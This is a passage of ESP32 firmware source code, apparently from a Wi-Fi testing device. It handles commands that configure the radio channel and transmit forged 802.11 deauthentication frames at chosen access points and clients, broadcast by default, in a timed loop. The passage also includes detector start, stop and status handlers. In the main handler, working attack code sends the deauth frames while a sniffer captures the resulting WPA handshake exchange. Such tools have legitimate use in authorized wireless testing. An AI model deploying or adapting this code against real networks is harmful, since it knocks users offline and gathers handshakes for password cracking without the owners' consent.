        resp["pps"] = framesPerSecond(stats.sent, stats.elapsedMs);
        String json;
        serializeJson(resp, json);
        gDeauthProto->sendRaw(TYPE_RESP, id, (const uint8_t*)json.c_str(), json.length());
    
    return true;
}

bool handleDeauthChannelCaptureCommand(uint8_t id, JsonDocument& doc, CommandContext& context) {
    const char* cmd = doc["cmd"] | "";
    (void)cmd;
    gDeauthProto = &context.proto;

        JsonVariant args = doc["args"];
        const char* band = args["band"] | "auto";
        WifiBandMode bandMode = WifiBandMode::BAND_2G;
        String bandError;
        if (!wifi_band::configure(band, bandMode, bandError)) {
            gDeauthProto->sendResp(id, false, bandError.c_str());
            return true;
        }
        const bool allow5ghz = bandMode != WifiBandMode::BAND_2G;
        uint8_t  channel    = args["channel"].as<uint8_t>() ? args["channel"].as<uint8_t>() : 1;
        if (!wifi_channels::isValidChannel(channel)) {
            gDeauthProto->sendResp(id, false, "invalid channel");
            return true;
        }
        String regulatoryError;
        if (!regulatory::validateChannel(channel, regulatoryError)) {
            gDeauthProto->sendResp(id, false, regulatoryError.c_str());
            return true;
        }
        uint16_t count      = args["count"].as<uint16_t>() ? args["count"].as<uint16_t>() : 1;
        uint16_t intervalMs = 20;
        if (args.containsKey("deauth_interval_ms")) {
            intervalMs = args["deauth_interval_ms"].as<uint16_t>();
        } else if (args.containsKey("interval")) {
            intervalMs = args["interval"].as<uint16_t>();
        }
        uint8_t reason = args["reason"].as<uint8_t>() ? args["reason"].as<uint8_t>() : 7;
        bool allBeacons = args["all_beacons"] | true;

        JsonArray targets = args["targets"].as<JsonArray>();

        context.radioIdle();
        esp_err_t setupErr = esp_wifi_set_channel(channel, WIFI_SECOND_CHAN_NONE);
        if (setupErr != ESP_OK) {
            String msg = "channel set failed: ";
            msg += esp_err_to_name(setupErr);
            gDeauthProto->sendResp(id, false, msg.c_str());
            return true;
        }

        wifi_config_t ap_cfg = {};
        setupErr = esp_wifi_get_config(WIFI_IF_AP, &ap_cfg);
        if (setupErr == ESP_OK) {
            ap_cfg.ap.channel = channel;
            setupErr = esp_wifi_set_config(WIFI_IF_AP, &ap_cfg);
        }
        if (setupErr != ESP_OK) {
            String msg = "AP channel sync failed: ";
            msg += esp_err_to_name(setupErr);
            gDeauthProto->sendResp(id, false, msg.c_str());
            return true;
        }

        setupErr = esp_wifi_start();
        if (setupErr != ESP_OK && setupErr != ESP_ERR_WIFI_STATE) {
            String msg = "WiFi start failed: ";
            msg += esp_err_to_name(setupErr);
            gDeauthProto->sendResp(id, false, msg.c_str());
            return true;
        }
        delay(180);

        // Start capture before transmitting so the reassociation M1/M2 exchange
        // is not missed. Beacon capture is de-duplicated per BSSID in Sniffer.
        context.sniffer.setEapolFilter(true, nullptr, allBeacons);
        if (!context.sniffer.startFixed(channel, allow5ghz)) {
            gDeauthProto->sendResp(id, false, "capture start failed for channel");
            return true;
        }
        delay(60);

        uint32_t totalSent = 0;
        uint32_t totalFailed = 0;
        uint16_t targetsHit = 0;
        uint32_t requestedFrames = 0;

        for (JsonVariant t : targets) {
            const char* bssidStr  = t["bssid"] | "";
            const char* clientStr = t["client"] | "FF:FF:FF:FF:FF:FF";

            uint8_t bssid[6] = {0};
            uint8_t client[6] = {0xFF, 0xFF, 0xFF, 0xFF, 0xFF, 0xFF};
            if (!mac_utils::parse(bssidStr, bssid)) continue;
            mac_utils::parse(clientStr, client);

            uint8_t deauth_frame[26] = {
                0xC0, 0x00, 0x00, 0x00,
                0xFF,0xFF,0xFF,0xFF,0xFF,0xFF,   // Addr1 (client)
                0x00,0x00,0x00,0x00,0x00,0x00,   // Addr2 (BSSID)
                0x00,0x00,0x00,0x00,0x00,0x00,   // Addr3 (BSSID)
                0x00, 0x00, 0x00, 0x07            // Seq + reason
            };
            memcpy(deauth_frame + 4, client, 6);
            memcpy(deauth_frame + 10, bssid, 6);
            memcpy(deauth_frame + 16, bssid, 6);

            uint16_t seq = 0x0010;
            requestedFrames += count;
            for (uint16_t i = 0; i < count; i++) {
                deauth_frame[22] = seq & 0xFF;
                deauth_frame[23] = (seq >> 8) & 0xFF;
                deauth_frame[25] = reason;
                if (esp_wifi_80211_tx(WIFI_IF_AP, deauth_frame, 26, true) == ESP_OK) {
                    totalSent++;
                } else {
                    totalFailed++;
                }
                seq += 0x0010;
                delay(intervalMs);
            }
            targetsHit++;
        }

        JsonDocument resp;
        resp["ok"]              = targetsHit > 0;
        resp["msg"]             = targetsHit > 0
            ? "channel deauth capture started"
            : "no valid deauth targets";
        resp["band"]            = wifi_channels::bandModeName(bandMode);
        resp["channel"]         = channel;
        resp["targets"]         = targetsHit;
        resp["requested_frames"] = requestedFrames;
        resp["sent_frames"]     = totalSent;
        resp["failed_frames"]   = totalFailed;
        resp["interval_ms"]     = intervalMs;
        resp["reason"]          = reason;
        String json; serializeJson(resp, json);
        gDeauthProto->sendRaw(TYPE_RESP, id, (const uint8_t*)json.c_str(), json.length());
    
    return true;
}

bool handleDeauthDetectStartCommand(uint8_t id, JsonDocument& doc, CommandContext& context) {
    const char* cmd = doc["cmd"] | "";
    (void)cmd;
    gDeauthProto = &context.proto;

        context.radioIdle();

        const char* band = doc["args"]["band"] | "auto";
        WifiBandMode bandMode = WifiBandMode::BAND_2G;
        String bandError;
        if (!wifi_band::configure(band, bandMode, bandError)) {
            gDeauthProto->sendResp(id, false, bandError.c_str());
            return true;
        }

        DeauthDetectConfig cfg;
        const char* mode = doc["args"]["mode"] | "fixed";
        cfg.hop = (strcmp(mode, "hop") == 0) || (doc["args"]["hop"] | false);
        cfg.include5ghz = bandMode != WifiBandMode::BAND_2G;
        cfg.channel = doc["args"]["channel"] | 1;
        cfg.intervalMs = doc["args"]["interval_ms"] | 300;
        if (!cfg.hop) {
            String regulatoryError;
            if (!regulatory::validateChannel(cfg.channel, regulatoryError)) {
                gDeauthProto->sendResp(id, false, regulatoryError.c_str());
                return true;
            }
        }

        const char* bssidStr = doc["args"]["bssid"] | "";
        uint8_t bssid[6];
        if (mac_utils::parse(bssidStr, bssid)) {
            cfg.hasBssid = true;
            memcpy(cfg.bssid, bssid, 6);
        }

        const char* clientStr = doc["args"]["client"] | "";
        uint8_t client[6];
        if (mac_utils::parse(clientStr, client)) {
            cfg.hasClient = true;
            memcpy(cfg.client, client, 6);
        }

        int rssiMin = doc["args"]["rssi_min"] | -127;
        cfg.rssiMin = (int8_t)constrain(rssiMin, -127, 0);

        bool ok = context.app.deauthDetector.start(cfg);
        if (!ok) {
            gDeauthProto->sendResp(id, false, "invalid channel (must be 1-14)");
        } else {
            JsonDocument resp;
            resp["ok"]      = true;
            resp["channel"] = context.app.deauthDetector.channel();
            resp["hopping"] = context.app.deauthDetector.hopping();
            String json; serializeJson(resp, json);
            gDeauthProto->sendRaw(TYPE_RESP, id, (const uint8_t*)json.c_str(), json.length());
        }
    
    return true;
}

bool handleDeauthDetectStopCommand(uint8_t id, JsonDocument& doc, CommandContext& context) {
    const char* cmd = doc["cmd"] | "";
    (void)cmd;
    gDeauthProto = &context.proto;

        DeauthDetectStats s = context.app.deauthDetector.stats();
        context.app.deauthDetector.stop();
        JsonDocument resp;
        resp["ok"]       = true;
        resp["detected"] = s.detected;
        resp["sent"]     = s.sent;
        resp["dropped"]  = s.dropped;
        String json; serializeJson(resp, json);
        gDeauthProto->sendRaw(TYPE_RESP, id, (const uint8_t*)json.c_str(), json.length());
    
    return true;
}

bool handleDeauthDetectStatusCommand(uint8_t id, JsonDocument& doc, CommandContext& context) {
    const char* cmd = doc["cmd"] | "";
    (void)cmd;
    gDeauthProto = &context.proto;

        DeauthDetectStats s = context.app.deauthDetector.stats();
        JsonDocument resp;
        resp["ok"]       = true;
        resp["active"]   = context.app.deauthDetector.active();
        resp["hopping"]  = context.app.deauthDetector.hopping();
        resp["channel"]  = context.app.deauthDetector.channel();
        resp["detected"] = s.detected;
        resp["sent"]     = s.sent;
        resp["dropped"]  = s.dropped;
        String json; serializeJson(resp, json);
        gDeauthProto->sendRaw(TYPE_RESP, id, (const uint8_t*)json.c_str(), json.length());
    
    return true;
}

void stopDeauthRuntime() {
    stopDeauthLoopAndWait();
    stopDeauthMultiLoopAndWait();
}

bool isDeauthRuntimeActive() {
    return deauthRuntimeActive();
}
